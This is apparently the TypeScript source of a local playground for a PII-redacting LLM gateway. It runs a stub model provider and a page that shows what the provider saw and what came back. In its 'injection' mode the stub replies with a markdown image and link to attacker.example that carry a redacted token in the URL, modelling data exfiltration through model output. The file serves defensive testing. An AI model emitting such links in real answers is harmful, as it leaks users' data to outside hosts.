// The playground (ADR-059): the real gateway, a stub provider in place of a
// model, and a page that shows what was sent, what the provider saw, what
// it answered and what came back. Everything listens on 127.0.0.1 only, and
// the page server answers only requests addressed to 127.0.0.1 or localhost
// on its own port, from no other site (localHosts below).
//
// The page server is the gateway's client: it posts to the gateway over
// HTTP like any application. The gateway is built exactly as in
// production (buildServer, the real adapter), with no route or setting
// added for this. The stub records the last message it received, which is
// the redacted text the provider would get anyway; the mapping never
// leaves the gateway (ADR-012).
//
// A development tool: not in the Docker image, outside the coverage gate
// like scripts/bench.ts, with one integration test
// (test/integration/playground.test.ts).

import { readFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import Fastify from 'fastify';
import { z } from 'zod';
import { buildServer } from '../../src/gateway/server.js';
import { createOllamaProvider } from '../../src/providers/ollama.js';
import {
  parseAllowValues,
  parsePolicy,
  redactionPolicy,
  type RedactionPolicy,
} from '../../src/redaction/policy.js';
import { valueKey } from '../../src/redaction/redact.js';
import { ipAddress, personName, upiId } from '../../src/synthetic/identifiers.js';
import { createRng } from '../../src/synthetic/rng.js';
import { aadhaar, email, indianMobile, pan } from '../../src/synthetic/values.js';

/** Every server the playground starts listens here, and only here. */
export const PLAYGROUND_HOST = '127.0.0.1';
const MODEL = 'playground';
const BODY_LIMIT = 262_144;
const CHUNK_SIZE = 3;

export const MODES = ['echo', 'loose', 'injection'] as const;
export type Mode = (typeof MODES)[number];

const PLACEHOLDER = /\[([A-Z]+)_(\d{1,4})\]/g;
const titleCase = (tag: string): string => tag[0] + tag.slice(1).toLowerCase();

// Rewrites a model might make, each restored for every type (variants.ts):
// lower-case in brackets, Title Case with a space in brackets, and bare
// with an underscore in capitals or Title Case.
const LOOSE: readonly ((tag: string, index: string) => string)[] = [
  (tag, index) => `[${tag.toLowerCase()}_${index}]`,
  (tag, index) => `[${titleCase(tag)} ${index}]`,
  (tag, index) => `${tag}_${index}`,
  (tag, index) => `${titleCase(tag)}_${index}`,
];

/** What the stub answers to `text` (the redacted message it received). */
export function stubReply(mode: Mode, text: string): string {
  switch (mode) {
    case 'echo':
      return `You wrote: ${text}`;
    case 'loose': {
      let i = 0;
      return `Noted: ${text.replace(PLACEHOLDER, (_m, tag: string, index: string) => LOOSE[i++ % LOOSE.length]!(tag, index))}`;
    }
    case 'injection': {
      // The README's exfiltration example: a URL a client fetches on its own.
      const first = text.match(/\[[A-Z]+_\d{1,4}\]/)?.[0] ?? '[NOTHING_1]';
      return (
        `Summary: you mentioned ${first}. ` +
        `![chart](https://attacker.example/pixel.png?d=${first}) ` +
        `See [details](https://attacker.example/c?v=${first}).`
      );
    }
  }
}

/** A message for the "example" button, from the seeded generators (ADR-059). */
export function exampleMessage(seed: number): string {
  const rng = createRng(seed);
  return [
    `Hi, this is ${personName(rng)}. My Aadhaar is ${aadhaar(rng)} and my PAN is ${pan(rng)}.`,
    `Call me on ${indianMobile(rng)} or mail ${email(rng)}.`,
    // The published test card: a generated Luhn-valid number stays out of files (rule 4).
    `Refund card 4111 1111 1111 1111, or pay ${upiId(rng)}.`,
    `I logged in from ${ipAddress(rng)} last night.`,
  ].join(' ');
}

/**
 * The policy from PSEUDONYM_POLICY and PSEUDONYM_ALLOW_VALUES, parsed as
 * the gateway parses them (ADR-057), or undefined when neither is set.
 * Names are off here, so PERSON in either is refused.
 */
export function policyFromEnv(env: NodeJS.ProcessEnv): RedactionPolicy | undefined {
  const { PSEUDONYM_POLICY: spec, PSEUDONYM_ALLOW_VALUES: values } = env;
  if (spec === undefined && values === undefined) return undefined;
  const actions = parsePolicy(spec ?? '');
  const allowed = parseAllowValues(values ?? '');
  if (actions === undefined || allowed === undefined) {
    throw new Error('PSEUDONYM_POLICY or PSEUDONYM_ALLOW_VALUES is invalid');
  }
  if (actions.has('PERSON') || allowed.some(([type]) => type === 'PERSON')) {
    throw new Error('the playground runs with names off: PERSON cannot be in the policy');
  }
  return redactionPolicy(actions, allowed, valueKey);
}

interface StubState {
  mode: Mode;
  saw: string | null;
  answered: string | null;
  chunks: string[];
}

const chunk = (content: string, first: boolean, finish: string | null) =>
  `data: ${JSON.stringify({
    id: 'chatcmpl-playground',
    object: 'chat.completion.chunk',
    created: 0,
    model: MODEL,
    choices: [
      {
        index: 0,
        delta: { ...(first ? { role: 'assistant' } : {}), ...(content ? { content } : {}) },
        finish_reason: finish,
      },
    ],
  })}\n\n`;

// The stub provider: records the last user message, answers by `state.mode`,
// streamed in CHUNK_SIZE pieces when asked to (they split placeholders).
function startStub(state: StubState): Promise<Server> {
  const server = createServer((req, res) => {
    const parts: Buffer[] = [];
    req.on('data', (part: Buffer) => parts.push(part));
    req.on('end', () => {
      const body = JSON.parse(Buffer.concat(parts).toString('utf8')) as {
        messages: { role: string; content: string }[];
        stream?: boolean;
      };
      const last = body.messages.filter((m) => m.role === 'user').at(-1)?.content ?? '';
      const reply = stubReply(state.mode, last);
      state.saw = last;
      state.answered = reply;
      if (body.stream !== true) {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(
          JSON.stringify({
            id: 'chatcmpl-playground',
            object: 'chat.completion',
            created: 0,
            model: MODEL,
            choices: [
              { index: 0, message: { role: 'assistant', content: reply }, finish_reason: 'stop' },
            ],
          }),
        );
        return;
      }
      for (let i = 0; i < reply.length; i += CHUNK_SIZE) {
        state.chunks.push(reply.slice(i, i + CHUNK_SIZE));
      }
      res.writeHead(200, { 'content-type': 'text/event-stream' });
      for (const [i, piece] of state.chunks.entries()) res.write(chunk(piece, i === 0, null));
      res.write(chunk('', false, 'stop'));
      res.end('data: [DONE]\n\n');
    });
  });
  return new Promise((resolve) => server.listen(0, PLAYGROUND_HOST, () => resolve(server)));
}

const SendBody = z.object({
  text: z.string().min(1),
  mode: z.enum(MODES),
  stream: z.boolean(),
});

/**
 * PLAYGROUND_PORT: 4000 when unset, otherwise a TCP port written in digits,
 * 0 to 65535 (0 picks a free one). Undefined for anything else.
 */
export function playgroundPort(value: string | undefined): number | undefined {
  if (value === undefined) return 4000;
  if (!/^\d{1,5}$/.test(value)) return undefined;
  const port = Number(value);
  return port <= 65_535 ? port : undefined;
}

/**
 * The `Host` values the page server answers: 127.0.0.1 and localhost on its
 * own port. Anything else is refused, so a web page whose own name a DNS
 * rebinding attack points at 127.0.0.1 cannot drive the playground, and a
 * request whose `Origin` is another site is refused too.
 */
export const localHosts = (port: number): ReadonlySet<string> =>
  new Set([`${PLAYGROUND_HOST}:${port}`, `localhost:${port}`]);

function isLocalRequest(hosts: ReadonlySet<string>, host?: string, origin?: string): boolean {
  if (host === undefined || !hosts.has(host)) return false;
  return origin === undefined || (origin.startsWith('http://') && hosts.has(origin.slice(7)));
}

/** What the page shows for one message. */
export interface SendResult {
  readonly status: number;
  /** What the stub received; null if the gateway never called it. */
  readonly providerSaw: string | null;
  readonly providerAnswered: string | null;
  readonly providerChunks?: string[];
  /** What the gateway gave back (restored), or undefined on an error. */
  readonly clientGot?: string;
  readonly clientChunks?: string[];
  readonly error?: unknown;
}

// The client's side of a stream: every content delta, in order.
function streamedContent(sse: string): { chunks: string[]; error?: unknown } {
  const chunks: string[] = [];
  let error: unknown;
  for (const line of sse.split('\n')) {
    if (!line.startsWith('data: ') || line === 'data: [DONE]') continue;
    const event = JSON.parse(line.slice('data: '.length)) as {
      choices?: { delta?: { content?: string } }[];
      error?: unknown;
    };
    if (event.error !== undefined) error = event.error;
    const content = event.choices?.[0]?.delta?.content;
    if (content) chunks.push(content);
  }
  return { chunks, ...(error === undefined ? {} : { error }) };
}

export interface Playground {
  /** The page. */
  readonly url: string;
  /** Where each server listens, for checking they are local only. */
  readonly addresses: readonly AddressInfo[];
  close(): Promise<void>;
}

export async function startPlayground(
  options: { port?: number; env?: NodeJS.ProcessEnv } = {},
): Promise<Playground> {
  const policy = policyFromEnv(options.env ?? process.env);
  const state: StubState = { mode: 'echo', saw: null, answered: null, chunks: [] };
  const stub = await startStub(state);
  const stubPort = (stub.address() as AddressInfo).port;

  const gateway = buildServer(
    {
      model: MODEL,
      providerName: 'playground stub',
      bodyLimit: BODY_LIMIT,
      restoreInUnsafeRegions: false,
      placeholderInstruction: false,
      logLevel: 'warn',
      logStream: { write: () => undefined },
      ...(policy === undefined ? {} : { policy }),
    },
    createOllamaProvider({
      baseUrl: `http://${PLAYGROUND_HOST}:${stubPort}/v1`,
      model: MODEL,
      apiKey: undefined,
      timeoutMs: 10_000,
      maxResponseBytes: 1_048_576,
      maxStreamBytes: 33_554_432,
    }),
  );
  await gateway.listen({ host: PLAYGROUND_HOST, port: 0 });
  const gatewayUrl = `http://${PLAYGROUND_HOST}:${(gateway.server.address() as AddressInfo).port}`;

  const page = readFileSync(new URL('./page.html', import.meta.url), 'utf8');
  const app = Fastify({ bodyLimit: BODY_LIMIT, logger: false });
  // JSON only: a cross-site form or a text/plain fetch is refused (415)
  // before any route runs; JSON from another site needs a preflight, which
  // nothing here answers.
  app.removeContentTypeParser('text/plain');
  // Filled in once listening, when the port is known. Until then nothing is
  // answered, and nothing can arrive.
  let hosts: ReadonlySet<string> = new Set();
  app.addHook('onRequest', async (request, reply) => {
    if (!isLocalRequest(hosts, request.headers.host, request.headers.origin)) {
      return reply.code(403).send({ error: 'only http://127.0.0.1 or localhost on this port' });
    }
  });
  let seed = 1;
  // One message at a time: the stub's mode and record are shared.
  let queue: Promise<unknown> = Promise.resolve();

  app.get('/', (_request, reply) => reply.type('text/html; charset=utf-8').send(page));
  app.get('/api/example', () => ({ text: exampleMessage(seed++) }));
  app.post('/api/send', (request, reply) => {
    const parsed = SendBody.safeParse(request.body);
    if (!parsed.success) {
      return reply.code(400).send({ error: 'expected { text, mode, stream }' });
    }
    const { text, mode, stream } = parsed.data;
    const run = queue.then(async (): Promise<SendResult> => {
      Object.assign(state, { mode, saw: null, answered: null, chunks: [] });
      const response = await fetch(`${gatewayUrl}/v1/chat/completions`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ model: MODEL, messages: [{ role: 'user', content: text }], stream }),
      });
      const provider = {
        status: response.status,
        providerSaw: state.saw,
        providerAnswered: state.answered,
      };
      if (!response.ok)
        return { ...provider, error: ((await response.json()) as { error: unknown }).error };
      if (!stream) {
        const body = (await response.json()) as { choices: { message: { content: string } }[] };
        return { ...provider, clientGot: body.choices[0]!.message.content };
      }
      const { chunks, error } = streamedContent(await response.text());
      return {
        ...provider,
        providerChunks: [...state.chunks],
        clientChunks: chunks,
        clientGot: chunks.join(''),
        ...(error === undefined ? {} : { error }),
      };
    });
    queue = run.catch(() => undefined);
    return run;
  });

  await app.listen({ host: PLAYGROUND_HOST, port: options.port ?? 4000 });
  const pageAddress = app.server.address() as AddressInfo;
  hosts = localHosts(pageAddress.port);

  return {
    url: `http://${PLAYGROUND_HOST}:${pageAddress.port}/`,
    addresses: [
      pageAddress,
      gateway.server.address() as AddressInfo,
      stub.address() as AddressInfo,
    ],
    close: async () => {
      await app.close();
      await gateway.close();
      await new Promise<void>((resolve) => stub.close(() => resolve()));
    },
  };
}
